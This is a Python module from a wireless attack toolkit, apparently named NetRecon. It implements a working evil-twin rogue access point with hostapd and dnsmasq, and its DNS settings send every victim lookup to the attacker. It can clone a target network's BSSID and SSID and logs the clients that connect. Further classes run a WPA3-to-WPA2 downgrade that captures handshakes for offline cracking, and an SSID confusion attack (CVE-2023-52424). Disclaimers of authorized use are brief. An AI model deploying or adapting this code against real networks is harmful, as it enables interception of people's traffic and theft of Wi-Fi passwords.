"""
NetRecon — Evil Twin AP Engine
Orchestrates hostapd + dnsmasq to create a rogue Access Point
that mimics a legitimate network. Supports Open, WPA2-PSK modes,
client monitoring, and graceful cleanup.

⚠️  Authorized testing only. Illegal on unauthorized networks.
"""

from __future__ import annotations

import atexit
import os
import re
import subprocess
import threading
import time
from pathlib import Path
from typing import Callable, Optional

from netrecon.utils.console import console, print_info, print_success, print_warning

# Config file paths
_HOSTAPD_CONF  = Path("/tmp/netrecon_hostapd.conf")
_DNSMASQ_CONF  = Path("/tmp/netrecon_dnsmasq.conf")

# ── Config templates ──────────────────────────────────────────────────────────

HOSTAPD_BASE = """\
interface={interface}
driver=nl80211
ssid={ssid}
hw_mode=g
channel={channel}
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
wmm_enabled=0
{wpa_block}"""

WPA2_BLOCK = """\
wpa=2
wpa_passphrase={password}
wpa_key_mgmt=WPA-PSK
wpa_pairwise=TKIP
rsn_pairwise=CCMP"""

DNSMASQ_CONF_TPL = """\
interface={interface}
dhcp-range=192.168.100.10,192.168.100.200,255.255.255.0,12h
dhcp-option=3,192.168.100.1
dhcp-option=6,192.168.100.1
server=8.8.8.8
log-queries
address=/#/192.168.100.1"""


def generate_hostapd_config(
    interface: str,
    ssid:      str,
    channel:   int,
    security:  str = "open",
    password:  str = "",
    bssid:     Optional[str] = None,
) -> str:
    """Generate and write a hostapd.conf file.

    Args:
        interface: AP interface (e.g. ``"wlan1"``).
        ssid:      Network name to broadcast.
        channel:   WiFi channel (1-14).
        security:  ``"open"`` or ``"wpa2"``.
        password:  PSK for WPA2 (ignored for open).
        bssid:     Optional custom BSSID (MAC) for the AP.

    Returns:
        Path to the written config file.
    """
    wpa_block = WPA2_BLOCK.format(password=password) if security == "wpa2" else ""
    conf = HOSTAPD_BASE.format(
        interface=interface, ssid=ssid, channel=channel, wpa_block=wpa_block
    )
    if bssid:
        conf += f"\nbssid={bssid}"
    _HOSTAPD_CONF.write_text(conf.strip() + "\n")
    return str(_HOSTAPD_CONF)


def generate_dnsmasq_config(interface: str) -> str:
    """Generate and write a dnsmasq.conf for the rogue AP subnet.

    Args:
        interface: AP interface (e.g. ``"wlan1"``).

    Returns:
        Path to the written config file.
    """
    _DNSMASQ_CONF.write_text(DNSMASQ_CONF_TPL.format(interface=interface).strip() + "\n")
    return str(_DNSMASQ_CONF)


def _setup_ap_interface(interface: str) -> None:
    """Assign the gateway IP to the rogue AP interface."""
    subprocess.run(["ip", "link", "set", interface, "up"], capture_output=True)
    subprocess.run(["ip", "addr", "flush", "dev", interface], capture_output=True)
    subprocess.run(
        ["ip", "addr", "add", "192.168.100.1/24", "dev", interface],
        capture_output=True,
    )


class EvilTwinAP:
    """Rogue Access Point orchestrator — hostapd + dnsmasq.

    Usage::

        ap = EvilTwinAP(ssid="FreeWifi", channel=6, interface="wlan1")
        ap.start()
        # wait for clients...
        ap.stop()
    """

    def __init__(
        self,
        ssid:      str,
        channel:   int,
        interface: str,
        security:  str = "open",
        password:  str = "",
        bssid:     Optional[str] = None,
        on_client: Optional[Callable[[dict], None]] = None,
    ):
        """
        Args:
            ssid:       SSID to broadcast.
            channel:    WiFi channel (1-14).
            interface:  AP-capable wireless interface (e.g. ``"wlan1"``).
            security:   ``"open"`` or ``"wpa2"``.
            password:   WPA2 PSK.
            bssid:      Override BSSID (useful when cloning an AP).
            on_client:  Callback called with ``{"mac": ..., "ip": ...}`` on connection.
        """
        self.ssid      = ssid
        self.channel   = channel
        self.interface = interface
        self.security  = security
        self.password  = password
        self.bssid     = bssid
        self.on_client = on_client

        self._hostapd_proc:  Optional[subprocess.Popen] = None
        self._dnsmasq_proc:  Optional[subprocess.Popen] = None
        self._monitor_thread: Optional[threading.Thread] = None
        self._running = False
        self.clients: list[dict] = []      # [{mac, ip, time}]
        self.log_lines: list[str] = []     # raw hostapd stdout

        atexit.register(self.stop)

    # ── Lifecycle ─────────────────────────────────────────────────────────────

    def start(self) -> None:
        """Launch hostapd and dnsmasq in background processes."""
        _setup_ap_interface(self.interface)

        conf_path = generate_hostapd_config(
            self.interface, self.ssid, self.channel,
            self.security, self.password, self.bssid,
        )
        dns_path = generate_dnsmasq_config(self.interface)

        # Launch hostapd
        self._hostapd_proc = subprocess.Popen(
            ["hostapd", conf_path],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            text=True, bufsize=1,
        )

        # Launch dnsmasq
        self._dnsmasq_proc = subprocess.Popen(
            ["dnsmasq", "-C", dns_path, "--no-daemon"],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            text=True, bufsize=1,
        )

        self._running = True
        self._monitor_thread = threading.Thread(
            target=self._monitor_output, daemon=True, name="evil-twin-monitor"
        )
        self._monitor_thread.start()

    def stop(self) -> None:
        """Terminate hostapd and dnsmasq, tear down interface IP."""
        self._running = False
        for proc in (self._hostapd_proc, self._dnsmasq_proc):
            if proc and proc.poll() is None:
                proc.terminate()
                try:
                    proc.wait(timeout=3)
                except subprocess.TimeoutExpired:
                    proc.kill()
        # Remove interface IP
        subprocess.run(
            ["ip", "addr", "flush", "dev", self.interface],
            capture_output=True,
        )
        # Clean up temp files
        for f in (_HOSTAPD_CONF, _DNSMASQ_CONF):
            f.unlink(missing_ok=True)

    def is_running(self) -> bool:
        return (
            self._running
            and self._hostapd_proc is not None
            and self._hostapd_proc.poll() is None
        )

    def clone_target(self, bssid: str, ssid: str, channel: int) -> None:
        """Configure this AP to clone a target network.

        Args:
            bssid:   Target AP BSSID to copy.
            ssid:    Target SSID.
            channel: Target channel.
        """
        self.bssid   = bssid
        self.ssid    = ssid
        self.channel = channel

    # ── Internal output monitor ───────────────────────────────────────────────

    def _monitor_output(self) -> None:
        """Parse hostapd stdout for client association events."""
        if not self._hostapd_proc:
            return
        for line in self._hostapd_proc.stdout:
            line = line.strip()
            if line:
                self.log_lines.append(line)
                if len(self.log_lines) > 200:
                    self.log_lines.pop(0)
            # Detect: "AP-STA-CONNECTED aa:bb:cc:dd:ee:ff"
            m = re.match(r"AP-STA-CONNECTED\s+([\da-fA-F:]{17})", line)
            if m:
                client = {"mac": m.group(1).upper(), "time": time.strftime("%H:%M:%S"), "ip": "—"}
                self.clients.append(client)
                if self.on_client:
                    try:
                        self.on_client(client)
                    except Exception:
                        pass
            if not self._running:
                break


# ─────────────────────────────────────────────────────────────────────────────
# WPA3 Downgrade Attack
# ─────────────────────────────────────────────────────────────────────────────

class WPA3DowngradeAP(EvilTwinAP):
    """Evil Twin that forces WPA3-capable devices to use WPA2 instead.

    How it works (simple explanation)
    -----------------------------------
    WPA3 is the newest, safest WiFi security standard.  However, many
    routers run in "Transition Mode" — they support BOTH WPA2 and WPA3
    so older devices can still connect.

    If we create a fake AP with the same SSID but ONLY WPA2 (no WPA3),
    some devices will automatically fall back to WPA2 to connect.  Once
    they do, we can capture the WPA2 4-way handshake and crack it offline.

    The captured handshake is automatically saved for use with the
    password cracker module.

    ⚠  Only effective against devices in WPA3 Transition Mode (very common
       in consumer routers).  WPA3-only devices are not affected.

    Usage::

        ap = WPA3DowngradeAP(
            ssid="HomeWifi",
            channel=6,
            interface="wlan1",
            bssid="AA:BB:CC:DD:EE:FF",   # match real AP's BSSID
            capture_dir="output/captures",
        )
        ap.start()    # starts rogue AP + airodump-ng handshake capture
        time.sleep(120)
        ap.stop()
        if ap.handshake_captured:
            print(f"Handshake saved to: {ap.handshake_path}")
    """

    def __init__(
        self,
        ssid:         str,
        channel:      int,
        interface:    str,
        bssid:        Optional[str] = None,
        capture_dir:  str = "output/captures",
        on_client:    Optional[callable] = None,
    ):
        # Force WPA2-only (no WPA3/SAE)
        super().__init__(
            ssid=ssid, channel=channel, interface=interface,
            security="wpa2", password="PLACEHOLDER",  # clients need to auth
            bssid=bssid, on_client=on_client,
        )
        self._capture_dir  = Path(capture_dir)
        self._capture_dir.mkdir(parents=True, exist_ok=True)
        self._airodump_proc: Optional[subprocess.Popen] = None
        self.handshake_captured = False
        self.handshake_path: Optional[str] = None

    def start(self) -> None:
        """Launch the WPA2-only rogue AP and begin handshake capture."""
        super().start()
        time.sleep(2)   # let hostapd settle
        self._start_handshake_capture()

    def stop(self) -> None:
        """Stop the AP and handshake capture."""
        if self._airodump_proc and self._airodump_proc.poll() is None:
            self._airodump_proc.terminate()
            try:
                self._airodump_proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                self._airodump_proc.kill()
        super().stop()
        self._check_handshake()

    def _start_handshake_capture(self) -> None:
        """Run airodump-ng in background to capture WPA2 handshakes."""
        cap_prefix = str(self._capture_dir / "wpa3_downgrade")
        try:
            self._airodump_proc = subprocess.Popen(
                [
                    "airodump-ng", "--essid", self.ssid,
                    "--channel", str(self.channel),
                    "--write", cap_prefix,
                    "--output-format", "pcap",
                    "--write-interval", "5",
                    self.interface,
                ],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )
        except FileNotFoundError:
            print_warning("airodump-ng not found — handshake capture disabled.")

    def _check_handshake(self) -> None:
        """Check if a .cap file was written (handshake captured)."""
        for f in self._capture_dir.glob("wpa3_downgrade*.cap"):
            if f.stat().st_size > 1000:   # non-empty cap file
                self.handshake_captured = True
                self.handshake_path = str(f)
                print_success(f"WPA2 handshake saved: {f}")
                return
        if not self.handshake_captured:
            print_warning("No handshake captured yet — device may not have connected.")


# ─────────────────────────────────────────────────────────────────────────────
# SSID Confusion Attack (CVE-2023-52424)
# ─────────────────────────────────────────────────────────────────────────────

class SSIDConfusion(EvilTwinAP):
    """SSID Confusion Attack — CVE-2023-52424 (research mode only).

    How it works (simple explanation)
    -----------------------------------
    Some WiFi security standards (including WPA3) verify the BSSID
    (the router's unique hardware ID) but NOT the SSID (the human-readable
    name) during the connection process.

    This means:
    1. A device trusts "HomeWifi" because of the BSSID AA:BB:CC:DD:EE:FF.
    2. An attacker creates a rogue AP with the SAME BSSID but a DIFFERENT
       SSID (e.g. "FreeWifi_Unprotected") with weaker or no security.
    3. The device may auto-connect to the rogue AP because the BSSID matches,
       even though the SSID is different.

    This is a theoretical/research attack — real-world effectiveness depends
    on device firmware and network configuration.

    ⚠  This runs in RESEARCH-ONLY mode and requires explicit confirmation.
    ⚠  Confirmed to affect devices before 802.11 Rev 2024 amendment.

    Usage::

        ap = SSIDConfusion(
            real_bssid="AA:BB:CC:DD:EE:FF",
            real_ssid="HomeWifi",
            spoof_ssid="FreeWifi",
            channel=6,
            interface="wlan1",
        )
        # Must call with research=True
        ap.start(research=True)
    """

    def __init__(
        self,
        real_bssid:  str,
        real_ssid:   str,
        spoof_ssid:  str,
        channel:     int,
        interface:   str,
        on_client:   Optional[callable] = None,
    ):
        # Use real BSSID, different SSID, open security
        super().__init__(
            ssid=spoof_ssid, channel=channel, interface=interface,
            security="open", bssid=real_bssid, on_client=on_client,
        )
        self.real_ssid  = real_ssid
        self.spoof_ssid = spoof_ssid
        self.real_bssid = real_bssid

    def start(self, research: bool = False) -> None:
        """Launch SSID Confusion AP.

        Args:
            research: Must be ``True`` to confirm this is for authorized research only.

        Raises:
            PermissionError: If ``research=False``.
        """
        if not research:
            raise PermissionError(
                "SSIDConfusion requires explicit research=True confirmation.\n"
                "Only use in authorized lab environments.\n"
                "CLI: add --confirm-research flag."
            )
        print_warning(
            "[bold yellow]⚠ SSID Confusion (CVE-2023-52424) — Research Mode[/bold yellow]\n"
            f"  Real BSSID:  {self.real_bssid}\n"
            f"  Real SSID:   {self.real_ssid}\n"
            f"  Spoof SSID:  {self.spoof_ssid} (open, no auth)\n"
            "  This technique exploits BSSID trust without SSID binding.",
        )
        super().start()

